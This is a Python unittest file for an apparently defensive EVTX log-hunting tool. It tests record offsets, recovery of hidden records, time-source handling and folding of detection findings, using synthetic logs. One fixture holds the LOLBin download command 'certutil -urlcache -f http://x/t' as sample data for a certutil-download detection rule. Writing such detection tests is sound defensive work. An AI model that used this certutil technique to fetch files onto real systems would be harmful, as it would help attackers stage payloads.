"""Evidence locations, time handling, persistence events and damaged files. Every log here is synthetic,
written by tests/evtxwriter.py."""

import shutil
import struct
import tempfile
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path

from evtxwriter import Ev, write_evtx

from evtxhunter.evtx import build_event, read_events
from evtxhunter.hunter import hunt
from evtxhunter.rules import load_builtin

T0 = datetime(2026, 10, 30, 21, 0, 0, tzinfo=timezone.utc)


class TempDir(unittest.TestCase):
    def setUp(self):
        self.dir = Path(tempfile.mkdtemp())

    def tearDown(self):
        shutil.rmtree(self.dir, ignore_errors=True)

    def write(self, events, name="Security.evtx", **kw):
        path = self.dir / name
        write_evtx(path, events, **kw)
        return path


class Evidence(TempDir):
    def test_every_event_and_finding_points_at_its_record(self):
        events = [Ev(i, T0 + timedelta(seconds=i), 4688, data={"CommandLine": "certutil -urlcache -f http://x/t",
                                                                 "SubjectUserName": "u" * 200})
                  for i in range(1, 400)]
        path = self.write(events)
        raw = path.read_bytes()
        got = list(read_events(str(path)))
        self.assertEqual(len(got), 399)
        self.assertGreater(got[-1].offset, 0x11000)              # spans more than one chunk
        for e in got:
            self.assertEqual(raw[e.offset:e.offset + 4], b"**\0\0")
            self.assertEqual(struct.unpack_from("<Q", raw, e.offset + 8)[0], e.record_id)
            self.assertEqual(e.time_source, "event_time")
            self.assertEqual(e.written, e.time)
        findings, _ = hunt([path], load_builtin())
        f = next(f for f in findings if f.rule_id == "lolbin-certutil-download")
        self.assertEqual(f.count, 399)                             # folded into one finding ...
        self.assertEqual(len(f.record_offsets), len(f.record_ids))  # ... whose evidence lists stay aligned
        self.assertEqual(len(f.record_ids), 100)
        by_id = {e.record_id: e.offset for e in got}
        self.assertEqual(f.record_offsets, [by_id[i] for i in f.record_ids])
        self.assertEqual(f.time_source, "event_time")

    def test_hidden_records_have_their_own_offset(self):
        events = [Ev(i, T0 + timedelta(seconds=i), 4688, data={"CommandLine": f"cmd /c echo {i}"}) for i in range(1, 6)]
        path = self.write(events, hide={3})
        raw = path.read_bytes()
        hidden = next(e for e in read_events(str(path)) if e.recovered)
        self.assertEqual(hidden.record_id, 3)
        self.assertEqual(struct.unpack_from("<Q", raw, hidden.offset + 8)[0], 3)

    def test_without_a_system_time_the_record_time_is_used_and_says_so(self):
        e = build_event([], [], 7, T0)
        self.assertEqual((e.time, e.time_source), (T0, "record_written"))
        self.assertIsNone(build_event([], [], 7, None).time_source)


if __name__ == "__main__":
    unittest.main()
